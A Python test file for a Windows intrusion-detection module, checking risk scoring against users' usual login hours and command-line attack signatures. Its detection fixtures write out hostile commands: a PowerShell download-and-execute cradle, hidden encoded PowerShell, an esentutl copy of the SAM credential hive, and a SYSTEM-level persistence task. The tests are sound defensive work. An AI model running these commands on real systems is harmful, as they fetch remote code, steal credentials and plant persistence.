"""Tests for live rules v2 (no ES, no model). Plain runner: python this_file.py"""
import base64
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))
import live_rules as lr  # noqa: E402
from windows_cmdline_signals import has_attack_signature, strong_signals  # noqa: E402

EVENING_WORKER = lr.make_baseline([{"date": f"2026-12-{d:02d}", "hour": h, "priv_4672": 30, "ps_events": 60}
                                   for d in range(1, 11) for h in (18, 19, 20, 21, 22)])


def model(risk=66.0):
    return {"risk_score": risk, "severity": "medium", "alert": risk >= 57.5, "ml_score": 92.0, "baseline_score": 55.0,
            "raw_anomaly_score": 0.1,
            "reasons": ["isolation_forest_anomaly (score=92.0/100)", "unusual_login_hour_vs_user_baseline (10.04 vs 5.50)"]}


def ev(cmd="", code="4688", channel="Security", **ed):
    return {"process": {"command_line": cmd}, "winlog": {"event_id": code, "channel": channel, "event_data": ed}}


def test_usual_hour_is_quiet_and_unusual_hour_keeps_the_model():
    s = lr.score_live(model(), {"ps_events": 50, "priv_4672": 25}, "ali", 20, EVENING_WORKER)
    assert not s["alert"] and s["risk_score"] == 30.0 and not any("login_hour" in r for r in s["reasons"])
    assert lr.score_live(model(), {}, "ali", 3, EVENING_WORKER)["risk_score"] == 66.0


def test_unknown_user_keeps_the_full_model_risk():
    assert lr.score_live(model(), {}, "new_user", 20, None)["alert"]
    short = lr.make_baseline([{"date": "2026-12-01", "hour": 20, "priv_4672": 0, "ps_events": 0}])
    assert lr.score_live(model(), {}, "new_user", 20, short)["alert"]


def test_every_attack_rule_alerts_in_a_usual_hour():
    for sig in ({"suspicious_ps": 1}, {"failed_4625": 5}, {"recon_kinds": ["whoami", "net_user", "net_group"]},
                *({k: 1} for k in lr.STRONG_REASONS)):
        s = lr.score_live(model(5.0), sig, "ali", 20, EVENING_WORKER)
        assert s["alert"] and s["rule_hit"], sig


def test_volume_rules_use_the_users_own_limit():
    assert lr.score_live(model(5.0), {"priv_4672": 31}, "ali", 20, EVENING_WORKER)["risk_score"] == 15.0
    assert lr.score_live(model(5.0), {"priv_4672": 21}, "x", 20, None)["risk_score"] == 15.0


def test_service_accounts_are_rules_only():
    for n in ("SYSTEM", "PC01$", "EE4619EF-0B06-461E-8D81-CAB824717BB3", "MSSQL$SQLEXPRESS", "DWM-1"):
        assert lr.is_service_identity(n)
        assert not lr.score_live(model(), {}, n, 3, None)["alert"]
        assert lr.score_live(model(), {"suspicious_service": 1}, n, 3, None)["alert"]
    assert not lr.is_service_identity("sentinel_test") and not lr.is_service_identity("IT STOCK")


def test_powershell_text_needs_an_attack_signature():
    enc = base64.b64encode("Get-Process | Out-File a.txt".encode("utf-16-le")).decode()
    assert not has_attack_signature("HostApplication=powershell.exe -NoProfile -EncodedCommand " + enc)
    assert not has_attack_signature("Invoke-Expression $cmd")
    assert has_attack_signature("HostApplication=powershell.exe -noP -sta -w 1 -enc " + enc)
    assert has_attack_signature("iex (New-Object Net.WebClient).DownloadString('http://10.0.0.5/a')")


def test_strong_signals():
    assert strong_signals(ev(r"esentutl.exe  /y /vss C:\windows/system32/config/SAM /d C:\ProgramData\SAM")) == {"credential_dump"}
    assert strong_signals(ev(r"schtasks /create /F /tn X /tr notepad.exe /sc ONSTART /ru system /S WORKSTATION6")) == {"suspicious_task"}
    assert strong_signals(ev(code="4720")) == {"account_created"}
    assert strong_signals(ev(code="7045", channel="System", ImagePath="%COMSPEC% /c powershell -enc x")) == {"suspicious_service"}
    for benign in (r"schtasks /query /fo csv", r"schtasks /create /tn Backup /tr C:\tools\backup.exe /sc daily",
                   r"copy C:\app\config\settings.json D:\backup", r"reg query HKLM\SOFTWARE", "whoami /priv"):
        assert strong_signals(ev(benign)) == set(), benign
    assert strong_signals(ev(code="7045", channel="System", ImagePath=r"C:\Program Files\App\svc.exe")) == set()


if __name__ == "__main__":
    for name, fn in list(globals().items()):
        if name.startswith("test_") and callable(fn):
            fn()
            print("PASS", name)
